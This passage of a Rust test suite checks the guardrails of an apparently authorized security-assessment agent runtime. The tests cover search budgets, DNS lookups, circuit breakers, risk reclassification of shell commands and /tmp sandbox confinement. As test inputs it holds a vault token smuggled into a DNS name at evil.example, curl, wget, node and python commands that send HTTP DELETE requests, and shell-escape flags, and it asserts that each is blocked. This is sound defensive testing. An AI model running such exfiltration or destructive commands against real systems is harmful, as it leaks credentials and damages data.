        race_broker.set_web_intel_test_endpoint(host, &slow_base);
    }

    let search_tasks: Vec<_> = (0..4)
        .map(|idx| {
            let b = race_broker.clone();
            tokio::spawn(async move {
                b.web_intel_free_key_search(
                    ActorRole::Worker,
                    &format!("worker-{idx}"),
                    &StructuredIntelQuery {
                        query: format!("spring RCE {idx}"),
                        ..Default::default()
                    },
                    None,
                    None,
                )
                .await
            })
        })
        .collect();
    let mut search_ok = 0usize;
    let mut search_denied = 0usize;
    for t in search_tasks {
        match t.await.unwrap() {
            Ok(_) => search_ok += 1,
            Err(RuntimeError::Denied(r)) if r.contains("web_search budget of 1 is exhausted") => {
                search_denied += 1;
            }
            other => panic!("unexpected search result: {other:?}"),
        }
    }
    assert_eq!((search_ok, search_denied), (1, 3));

    let fetch_tasks: Vec<_> = (0..4)
        .map(|idx| {
            let b = race_broker.clone();
            tokio::spawn(async move {
                b.web_fetch(
                    ActorRole::Worker,
                    &format!("worker-{idx}"),
                    intel_fetch(&format!("https://github.com/advisories/page-{idx}"), None),
                )
                .await
            })
        })
        .collect();
    let mut fetch_ok = 0usize;
    let mut fetch_denied = 0usize;
    for t in fetch_tasks {
        match t.await.unwrap() {
            Ok(_) => fetch_ok += 1,
            Err(RuntimeError::Denied(r)) if r.contains("web_fetch budget of 1 is exhausted") => {
                fetch_denied += 1;
            }
            other => panic!("unexpected fetch result: {other:?}"),
        }
    }
    assert_eq!((fetch_ok, fetch_denied), (1, 3));
    assert_eq!(
        slow_hits.load(std::sync::atomic::Ordering::SeqCst),
        2,
        "strictly 1 upstream search + 1 upstream fetch must hit the network"
    );
    slow_srv.abort();
}

#[tokio::test]
async fn slice_a2_runtime_dns_lookup_doh_canary_dangling_cname_intel_guard_and_circuit_breaker() {
    use crate::DnsLookupRequest;
    use std::sync::atomic::{AtomicUsize, Ordering};

    // 1. Loopback JSON DoH stand-in serving records, wildcard canary, and dangling CNAME.
    let doh_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let doh_port = doh_listener.local_addr().unwrap().port();
    let doh_queries: Arc<std::sync::Mutex<Vec<String>>> =
        Arc::new(std::sync::Mutex::new(Vec::new()));
    let doh_queries_srv = Arc::clone(&doh_queries);
    let doh_srv = tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = doh_listener.accept().await else {
                break;
            };
            let qlog = Arc::clone(&doh_queries_srv);
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                let n = stream.read(&mut buf).await.unwrap_or(0);
                let req_line = String::from_utf8_lossy(&buf[..n])
                    .lines()
                    .next()
                    .unwrap_or("")
                    .to_string();
                let target_uri = req_line.split_whitespace().nth(1).unwrap_or("/");
                let full = format!("http://127.0.0.1{target_uri}");
                let parsed = url::Url::parse(&full).unwrap();
                let mut qname = String::new();
                let mut qtype = String::new();
                for (k, v) in parsed.query_pairs() {
                    if k == "name" {
                        qname = v.to_ascii_lowercase();
                    } else if k == "type" {
                        qtype = v.to_ascii_uppercase();
                    }
                }
                qlog.lock().unwrap().push(format!("{qname}:{qtype}"));

                let body_json = if qname == "api.wild.example" && qtype == "A" {
                    serde_json::json!({
                        "Status": 0,
                        "Answer": [{ "name": "api.wild.example.", "type": 1, "TTL": 120, "data": "198.51.100.42" }]
                    })
                } else if qname == "api.wild.example" && qtype == "TXT" {
                    serde_json::json!({
                        "Status": 0,
                        "Answer": [{ "name": "api.wild.example.", "type": 16, "TTL": 300, "data": "\"v=spf1 -all\"" }]
                    })
                } else if qname.ends_with(".wild.example") && qtype == "A" {
                    // Wildcard *.wild.example -> 198.51.100.99
                    serde_json::json!({
                        "Status": 0,
                        "Answer": [{ "name": format!("{qname}."), "type": 1, "TTL": 60, "data": "198.51.100.99" }]
                    })
                } else if qname == "legacy.clean.example" && (qtype == "CNAME" || qtype == "A") {
                    serde_json::json!({
                        "Status": 3,
                        "Answer": [{ "name": "legacy.clean.example.", "type": 5, "TTL": 300, "data": "unclaimed-app.azurewebsites.net." }]
                    })
                } else {
                    serde_json::json!({ "Status": 3 })
                };
                let body = body_json.to_string();
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/dns-json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = stream.write_all(resp.as_bytes()).await;
            });
        }
    });

    // 2. Blackhole upstream proxy for testing OSINT host transport circuit breaker.
    let bh_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let bh_port = bh_listener.local_addr().unwrap().port();
    let bh_accepts = Arc::new(AtomicUsize::new(0));
    let bh_accepts_srv = Arc::clone(&bh_accepts);
    let bh_srv = tokio::spawn(async move {
        loop {
            let Ok((stream, _)) = bh_listener.accept().await else {
                break;
            };
            bh_accepts_srv.fetch_add(1, Ordering::SeqCst);
            tokio::spawn(async move {
                let _hold = stream;
                tokio::time::sleep(Duration::from_secs(10)).await;
            });
        }
    });

    let temp = tempfile::tempdir().unwrap();
    let store = CaseStore::new(temp.path().join("case-dns"));
    let mut policy = BoundaryPolicy::authorized_assessment_default();
    assert!(
        policy
            .osint_allowed_hosts
            .iter()
            .any(|h| h == "dns.alidns.com")
    );
    assert!(policy.osint_allowed_hosts.iter().any(|h| h == "doh.pub"));
    policy.upstream_proxy = Some(format!("http://127.0.0.1:{bh_port}"));

    store
        .open_case(
            "case-dns",
            "DNS DoH + IntelGuard + OSINT circuit breaker",
            vec![
                TargetSpec::DomainWildcard {
                    pattern: "*.wild.example".into(),
                    exclude_hosts: Vec::new(),
                    notes: None,
                },
                TargetSpec::DomainWildcard {
                    pattern: "*.clean.example".into(),
                    exclude_hosts: Vec::new(),
                    notes: None,
                },
            ],
            policy,
        )
        .unwrap();

    let (tx, _) = broadcast::channel::<RuntimeEvent>(64);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();
    broker.set_web_intel_test_endpoint("dns.alidns.com", &format!("http://127.0.0.1:{doh_port}"));

    // Seed vault secret and verify `IntelGuard` blocks secret exfiltration via DNS labels!
    broker
        .write_vault_auth_profiles(
            ActorRole::Operator,
            "operator",
            r#"[{"role":"vip","origins":["https://api.wild.example"],"headers":{"Authorization":"Bearer SuperVaultSecretToken7788"}}]"#,
            true,
        )
        .unwrap();

    let leak_err = broker
        .dns_lookup(
            ActorRole::Worker,
            "worker-1",
            DnsLookupRequest {
                names: vec!["supervaultsecrettoken7788.evil.example".into()],
                ..Default::default()
            },
        )
        .await
        .unwrap_err();
    assert!(
        matches!(&leak_err, RuntimeError::Denied(msg) if msg.contains("credential")),
        "expected IntelGuard credential denial, got: {leak_err:?}"
    );
    assert!(
        doh_queries.lock().unwrap().is_empty(),
        "exfiltration attempt must be blocked before touching DoH"
    );

    // Legitimate in-scope domain lookup resolves records + wildcard canary + dangling CNAME!
    let dns_res = broker
        .dns_lookup(
            ActorRole::Worker,
            "worker-1",
            DnsLookupRequest {
                names: vec![
                    "api.wild.example".into(),
                    "shadow.wild.example".into(),
                    "legacy.clean.example".into(),
                ],
                record_types: vec!["A".into(), "AAAA".into(), "CNAME".into(), "TXT".into()],
                wildcard_check: true,
                intent_id: None,
            },
        )
        .await
        .unwrap();

    assert_eq!(dns_res.resolver_used, "doh:dns.alidns.com");
    assert!(dns_res.wildcard_detected);
    assert_eq!(dns_res.wildcard_ips, vec!["198.51.100.99".to_string()]);

    let api_entry = dns_res
        .names
        .iter()
        .find(|n| n.name == "api.wild.example")
        .unwrap();
    assert_eq!(api_entry.ips, vec!["198.51.100.42".to_string()]);
    assert!(!api_entry.wildcard_filtered);
    assert!(
        api_entry
            .records
            .iter()
            .any(|r| r.record_type == "TXT" && r.data.contains("v=spf1"))
    );

    let shadow_entry = dns_res
        .names
        .iter()
        .find(|n| n.name == "shadow.wild.example")
        .unwrap();
    assert!(
        shadow_entry.wildcard_filtered,
        "subdomain resolving solely to wildcard canary IP must be flagged wildcard_filtered"
    );

    assert_eq!(dns_res.dangling_cnames.len(), 1);
    assert_eq!(dns_res.dangling_cnames[0].name, "legacy.clean.example");
    assert_eq!(
        dns_res.dangling_cnames[0].cname_target,
        "unclaimed-app.azurewebsites.net"
    );

    let st = store.read_arc().unwrap();
    assert_eq!(
        st.artifacts[&dns_res.artifact_hash].media_type,
        holmes_kernel::DNS_LOOKUP_MEDIA_TYPE
    );
    assert_eq!(st.executions[&dns_res.execution_id].tool, "dns_lookup");

    // 3. External OSINT Host Transport Circuit Breaker trips after 2 timeouts and fast-fails 3rd call!
    broker.set_dns_override("crt.sh", vec!["93.184.216.34".parse().unwrap()]);
    for attempt in 1..=2 {
        let err = broker
            .http_request(
                ActorRole::Worker,
                "worker-1",
                HttpProbeRequest {
                    method: "GET".into(),
                    url: "http://crt.sh/?q=wild.example".into(),
                    timeout_secs: Some(1),
                    ..Default::default()
                },
            )
            .await
            .unwrap_err();
        assert!(
            matches!(err, RuntimeError::Http(_)),
            "attempt #{attempt} expected transport error, got {err:?}"
        );
    }
    assert_eq!(bh_accepts.load(Ordering::SeqCst), 2);

    let fast_start = std::time::Instant::now();
    let third_err = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: "http://crt.sh/?q=wild.example".into(),
                timeout_secs: Some(5),
                ..Default::default()
            },
        )
        .await
        .unwrap_err();
    let fast_elapsed = fast_start.elapsed();
    assert!(
        fast_elapsed < Duration::from_millis(250),
        "3rd OSINT call must fast-fail in < 250ms (well below 5s HTTP timeout), took {fast_elapsed:?}"
    );
    assert_eq!(
        bh_accepts.load(Ordering::SeqCst),
        2,
        "circuit-broken 3rd OSINT call must open 0 new TCP connections"
    );
    match third_err {
        RuntimeError::Http(msg) => {
            assert!(
                msg.contains("circuit-broken") && msg.contains("dns_lookup"),
                "unexpected circuit breaker message: {msg}"
            );
        }
        other => panic!("expected RuntimeError::Http circuit-breaker error, got {other:?}"),
    }

    doh_srv.abort();
    bh_srv.abort();
}

#[tokio::test]
async fn issue_83_command_reclassification_matrix_operator_exemption_and_blake3_stdin_operators() {
    use crate::{classify_non_operator_command, reclassify_shell_action_class};
    use holmes_kernel::{GlobalOperatorLanguage, PlatformEvolutionStore, RiskTier};

    let temp = tempfile::tempdir().unwrap();
    let evo_dir = temp.path().join("platform/evolution");
    let evo = PlatformEvolutionStore::new(&evo_dir);
    evo.ensure_seeded().unwrap();

    let case_dir = temp.path().join("case-83-rt");
    let store = CaseStore::new(&case_dir);
    let mut strict_policy = BoundaryPolicy::default();
    strict_policy
        .risk_rules
        .insert(RiskActionClass::LocalAnalysis, RiskTier::Auto);
    strict_policy
        .risk_rules
        .insert(RiskActionClass::NetworkRead, RiskTier::Auto);
    strict_policy
        .risk_rules
        .insert(RiskActionClass::NetworkWrite, RiskTier::Deny);
    store
        .open_case(
            "case-83-rt",
            "Verify #83 Phase 0 command risk reclassification & Layer 1 stdin operators",
            vec![TargetSpec::WebOrigin {
                origin: "http://127.0.0.1:9".into(),
                notes: None,
            }],
            strict_policy.clone(),
        )
        .unwrap();

    let (tx, _) = broadcast::channel::<RuntimeEvent>(128);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx)
        .unwrap()
        .with_evolution_store(Some(evo.clone()));
    let ws = store.workspace_dir();

    // Seed local fixture files for read-only vs mutating script inspection.
    broker
        .fs_write(
            ActorRole::Worker,
            "worker-1",
            "sample.txt",
            b"alpha|beta\nbeta\n",
        )
        .unwrap();
    broker
        .fs_write(ActorRole::Worker, "worker-1", "a.json", b"{\"ok\":true}\n")
        .unwrap();
    broker
        .fs_write(
            ActorRole::Worker,
            "worker-1",
            "intents/int-1/legit_get.py",
            b"import urllib.request, holmes_http\n# author and token_url metadata\nreq = urllib.request.Request('http://127.0.0.1:9/robots.txt', method='GET')\nprint('READONLY_GET_OK')\n",
        )
        .unwrap();
    broker
        .fs_write(
            ActorRole::Worker,
            "worker-1",
            "intents/int-1/sneaky_mut.py",
            b"import requests as r\nM = 'DELETE'\nr.request(M, 'http://127.0.0.1:9/api/item/1')\n",
        )
        .unwrap();

    // 1. Dynamic & write HTTP commands declaring `LocalAnalysis` ALL escalate to `NetworkWrite` and get Denied!
    for (cmd, args, cwd) in [
        (
            "sh",
            vec![
                "-c".to_string(),
                "M=DELETE; curl -X\"$M\" http://127.0.0.1:9/api".to_string(),
            ],
            None,
        ),
        (
            "wget",
            vec![
                "--method=DELETE".to_string(),
                "http://127.0.0.1:9/api".to_string(),
            ],
            None,
        ),
        (
            "node",
            vec!["-e".to_string(), "fetch(url,{method:'DELETE'})".to_string()],
            None,
        ),
        (
            "python3",
            vec![
                "-c".to_string(),
                "import requests as r; r.request(M, 'http://127.0.0.1:9/api')".to_string(),
            ],
            None,
        ),
        (
            "python3",
            vec!["sneaky_mut.py".to_string()],
            Some("intents/int-1"),
        ),
    ] {
        assert_eq!(
            reclassify_shell_action_class(
                ActorRole::Worker,
                RiskActionClass::LocalAnalysis,
                &ws,
                cwd,
                cmd,
                &args,
                None,
            ),
            RiskActionClass::NetworkWrite,
            "expected NetworkWrite escalation for {cmd} {args:?}"
        );
        let denied = broker
            .exec_shell(
                ActorRole::Worker,
                "worker-1",
                ShellExecRequest {
                    command: cmd.into(),
                    args,
                    cwd: cwd.map(ToOwned::to_owned),
                    env: BTreeMap::new(),
                    stdin: None,
                    timeout_secs: 5,
                    action_class: RiskActionClass::LocalAnalysis,
                    target: None,
                    intent_id: Some("int-1".into()),
                    session_slot: None,
                },
            )
            .await
            .unwrap_err();
        assert!(matches!(denied, RuntimeError::Denied(_)), "{denied:?}");
    }

    // 2. Interpreters & escape flags (`awk`, `sed`, `sort --compress-program=sh`, `rg --pre=./tools/x.sh`, `python3`)
    //    escalate to `>= NetworkRead`!
    for (cmd, args) in [
        (
            "awk",
            vec!["{print $1}".to_string(), "sample.txt".to_string()],
        ),
        (
            "sed",
            vec!["-n".to_string(), "1p".to_string(), "sample.txt".to_string()],
        ),
        (
            "sort",
            vec![
                "--compress-program=sh".to_string(),
                "sample.txt".to_string(),
            ],
        ),
        (
            "rg",
            vec![
                "--pre=./tools/x.sh".to_string(),
                "alpha".to_string(),
                "sample.txt".to_string(),
            ],
        ),
        ("python3", vec!["-c".to_string(), "print(42)".to_string()]),
    ] {
        assert_eq!(
            classify_non_operator_command(&ws, None, cmd, &args, None),
            RiskActionClass::NetworkRead,
            "expected NetworkRead for {cmd} {args:?}"
        );
    }

    // 3. `grep 'a|b' sample.txt` and `jq . a.json` remain `LocalAnalysis` (do NOT over-escalate `|`)!
    assert_eq!(
        classify_non_operator_command(&ws, None, "grep 'alpha|beta' sample.txt", &[], None),
        RiskActionClass::LocalAnalysis
    );
    assert_eq!(
        classify_non_operator_command(
            &ws,
            None,
            "grep",
            &["alpha|beta".into(), "sample.txt".into()],
            None,
        ),
        RiskActionClass::LocalAnalysis
    );
    assert_eq!(
        classify_non_operator_command(&ws, None, "jq . a.json", &[], None),
        RiskActionClass::LocalAnalysis
    );

    // 4. Legitimate read-only GET script stays `NetworkRead` (`Auto`) and executes cleanly!
    let legit = broker
        .exec_shell(
            ActorRole::Worker,
            "worker-1",
            ShellExecRequest {
                command: "python3".into(),
                args: vec!["legit_get.py".into()],
                cwd: Some("intents/int-1".into()),
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 10,
                action_class: RiskActionClass::LocalAnalysis,
                target: None,
                intent_id: Some("int-1".into()),
                session_slot: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(legit.exit_code, Some(0));
    assert!(legit.stdout_preview.contains("READONLY_GET_OK"));

    // 5. `ActorRole::Operator` (`run_shell`) is 100% exempt even when `NetworkRead` and `NetworkWrite` are `Deny`!
    let mut lockdown_policy = strict_policy.clone();
    lockdown_policy
        .risk_rules
        .insert(RiskActionClass::NetworkRead, RiskTier::Deny);
    let cur_rev = store.read_arc().unwrap().revision;
    store
        .update_policy(
            cur_rev,
            lockdown_policy,
            "lock down non-operator network classes",
        )
        .unwrap();

    let grep_local = broker
        .exec_shell(
            ActorRole::Worker,
            "worker-1",
            ShellExecRequest {
                command: "grep 'alpha|beta' sample.txt".into(),
                args: Vec::new(),
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 5,
                action_class: RiskActionClass::LocalAnalysis,
                target: None,
                intent_id: None,
                session_slot: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(grep_local.exit_code, Some(0));

    let op_exempt = broker
        .exec_shell(
            ActorRole::Operator,
            "operator",
            ShellExecRequest {
                command: "python3".into(),
                args: vec![
                    "-c".into(),
                    "print('OPERATOR_SHELL_EXEMPT') # curl -X DELETE".into(),
                ],
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 5,
                action_class: RiskActionClass::LocalAnalysis,
                target: None,
                intent_id: None,
                session_slot: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(op_exempt.exit_code, Some(0));
    assert!(op_exempt.stdout_preview.contains("OPERATOR_SHELL_EXEMPT"));

    // Restore default `NetworkRead => Auto` for global operator execution test.
    let cur_rev = store.read_arc().unwrap().revision;
    store
        .update_policy(cur_rev, strict_policy, "restore NetworkRead Auto")
        .unwrap();

    // 6. Global `operators/` execution via `stdin` + BLAKE3 tamper protection:
    evo.register_operator(
        ActorRole::Operator,
        "stdin-echo-op",
        GlobalOperatorLanguage::Python,
        "Verified read-only stdin operator test",
        RiskActionClass::NetworkRead,
        "import sys\nprint('GLOBAL_OP_STDIN_OK:' + ','.join(sys.argv[1:]))\n",
        None,
        true,
    )
    .unwrap();

    // Caller-supplied `stdin` is strictly rejected!
    let stdin_rejected = broker
        .run_global_operator(
            ActorRole::Worker,
            "worker-1",
            "stdin-echo-op",
            vec!["arg1".into()],
            Some("evil_stdin".into()),
            10,
            None,
            None,
        )
        .await
        .unwrap_err();
    assert!(
        matches!(stdin_rejected, RuntimeError::Denied(ref m) if m.contains("stdin")),
        "{stdin_rejected:?}"
    );

    // Valid BLAKE3-verified operator executes via `stdin` inside sandbox!
    let op_ok = broker
        .run_global_operator(
            ActorRole::Worker,
            "worker-1",
            "stdin-echo-op",
            vec!["alpha".into(), "beta".into()],
            None,
            10,
            None,
            None,
        )
        .await
        .unwrap();
    assert_eq!(op_ok.exit_code, Some(0));
    assert!(
        op_ok
            .stdout_preview
            .contains("GLOBAL_OP_STDIN_OK:alpha,beta"),
        "{}",
        op_ok.stdout_preview
    );

    // Tampering 1 single byte in `operators/scripts/stdin-echo-op.py` immediately returns `Denied`!
    let script_path = evo.operators_scripts_dir().join("stdin-echo-op.py");
    let mut raw_bytes = std::fs::read(&script_path).unwrap();
    *raw_bytes.last_mut().unwrap() ^= 0x01;
    std::fs::write(&script_path, &raw_bytes).unwrap();

    let tampered_err = broker
        .run_global_operator(
            ActorRole::Worker,
            "worker-1",
            "stdin-echo-op",
            vec!["alpha".into()],
            None,
            10,
            None,
            None,
        )
        .await
        .unwrap_err();
    assert!(
        matches!(tampered_err, RuntimeError::Denied(ref m) if m.contains("BLAKE3")),
        "1-byte tamper must return Denied before spawning: {tampered_err:?}"
    );
}

// ===========================================================================
// Holmes v4.1 Wave 2 TDD Unit Tests:
// 1. `LocalWorkspaceSandbox` `/tmp` & `/private/tmp` confinement + `EgressProxy` flood rate-gate
// 2. Passive `DomainFixtureBag` harvesting, `DELETE` tombstoning & Login `2xx` vault auto-persist
// 3. Test-role cross-write pre-authorization (`Risk Gate #1` Rule 6)
// 4. 0-Token `WireFootprintExtractor` (`CrossRoleReplay`, `FN1` symmetry, `setup_chain`, `error_oracles`, `validated_risk_coverages`)
// ===========================================================================

#[tokio::test]
async fn wave2_sandbox_tmp_confinement_and_proxy_flood_pacing_exempts_loopback() {
    use crate::{
        CommandSpec, DEFAULT_PROXY_MAX_RPS, LocalWorkspaceSandbox, compute_proxy_pacing_interval,
        is_loopback_proxy_host, rewrite_tmp_paths_for_workspace,
    };

    let temp = tempfile::tempdir().unwrap();
    let ws_dir = temp.path().join("workspace");
    let sandbox = LocalWorkspaceSandbox::new(&ws_dir);
    sandbox.prepare().unwrap();
    let ws_tmp = ws_dir.join("tmp");
    assert!(ws_tmp.is_dir(), "<workspace>/tmp must be pre-created");

    // 1. String rewriting: confines `/tmp/...` and `/private/tmp/...` while preserving URLs and `/tmp/holmes-*`.
    let rewritten = rewrite_tmp_paths_for_workspace(
        "cd /tmp && curl -s http://target.example/tmp/api -o /tmp/escape_test --dump=/private/tmp/hdrs --cdp=/tmp/holmes-cdp-99aa --rt=/private/tmp/holmes-runtime/browsers",
        &ws_dir,
    );
    let ws_tmp_str = ws_tmp.to_string_lossy();
    assert!(
        rewritten.contains(&format!("cd {ws_tmp_str} &&")),
        "bare /tmp must rewrite into <workspace>/tmp: {rewritten}"
    );
    assert!(
        rewritten.contains("http://target.example/tmp/api"),
        "URL path /tmp/api must NOT be mangled: {rewritten}"
    );
    assert!(
        rewritten.contains(&format!("-o {ws_tmp_str}/escape_test")),
        "/tmp/escape_test must rewrite into <workspace>/tmp/escape_test: {rewritten}"
    );
    assert!(
        rewritten.contains(&format!("--dump={ws_tmp_str}/hdrs")),
        "/private/tmp/hdrs must rewrite into <workspace>/tmp/hdrs: {rewritten}"
    );
    assert!(
        rewritten.contains("--cdp=/tmp/holmes-cdp-99aa")
            && rewritten.contains("--rt=/private/tmp/holmes-runtime/browsers"),
        "internal /tmp/holmes-* paths must stay untouched: {rewritten}"
    );

    // 2. Live child process execution verifies `/tmp/escape_test_*` never escapes to host `/tmp`
    //    and `TMPDIR`/`TMP`/`TEMP` all point inside `<workspace>/tmp`.
    let unique_file = format!(
        "escape_test_{}.txt",
        &uuid::Uuid::new_v4().simple().to_string()[..12]
    );
    let host_tmp_target = std::path::PathBuf::from("/tmp").join(&unique_file);
    let _ = fs::remove_file(&host_tmp_target);

    let mut attempt_override_env = BTreeMap::new();
    attempt_override_env.insert("TMPDIR".into(), "/tmp".into());
    attempt_override_env.insert("TMP".into(), "/tmp".into());
    attempt_override_env.insert("TEMP".into(), "/tmp".into());

    let out = sandbox
        .run(
            &CommandSpec {
                command: "sh".into(),
                args: vec![
                    "-c".into(),
                    format!(
                        "printf CONFINED_PAYLOAD > /tmp/{unique_file} && printf '%s|%s|%s|%s' \"$TMPDIR\" \"$TMP\" \"$TEMP\" /tmp/holmes-sock-keep"
                    ),
                ],
                cwd: None,
                env: attempt_override_env,
                stdin: None,
                timeout_secs: 10,
            },
            None,
            None,
        )
        .await
        .unwrap();
    assert_eq!(out.exit_code, Some(0));
    assert!(
        !host_tmp_target.exists(),
        "host /tmp/{unique_file} must NEVER be created!"
    );
    let jailed_target = ws_tmp.join(&unique_file);
    assert_eq!(
        fs::read_to_string(&jailed_target).unwrap(),
        "CONFINED_PAYLOAD"
    );
    let stdout_s = String::from_utf8_lossy(&out.stdout);
    let expected_env_line = format!("{ws_tmp_str}|{ws_tmp_str}|{ws_tmp_str}|/tmp/holmes-sock-keep");
    assert_eq!(stdout_s, expected_env_line);

    // 3. Outbound flood rate-gate exempts loopback hosts (0ms) and paces remote non-loopback origins.
    assert_eq!(DEFAULT_PROXY_MAX_RPS, 25);
    for lo in ["127.0.0.1", "localhost", "[::1]", "::1", "sub.localhost"] {
        assert!(is_loopback_proxy_host(lo), "{lo} must be loopback");
        assert_eq!(
            compute_proxy_pacing_interval(lo, None, Some(DEFAULT_PROXY_MAX_RPS)),
            None,
            "loopback host {lo} must have 0ms default flood pacing"
        );
        assert_eq!(
            compute_proxy_pacing_interval(lo, Some(0), Some(DEFAULT_PROXY_MAX_RPS)),
            None,
            "loopback host {lo} with rate_limit_ms=0 must have 0ms pacing"
        );
        assert_eq!(
            compute_proxy_pacing_interval(lo, Some(150), Some(DEFAULT_PROXY_MAX_RPS)),
            Some(Duration::from_millis(150)),
            "loopback host {lo} (e.g. SSH tunnel) MUST honor explicit operator rate_limit_ms=150"
        );
    }
    assert!(!is_loopback_proxy_host("fragile-appliance.corp.example"));
    assert_eq!(
        compute_proxy_pacing_interval(
            "fragile-appliance.corp.example",
            None,
            Some(DEFAULT_PROXY_MAX_RPS)
        ),
        Some(Duration::from_millis(40))
    );
    assert_eq!(
        compute_proxy_pacing_interval("fragile-appliance.corp.example", None, Some(100)),
        Some(Duration::from_millis(10))
    );
    assert_eq!(
        compute_proxy_pacing_interval("fragile-appliance.corp.example", Some(120), Some(25)),
        Some(Duration::from_millis(120))
    );
}
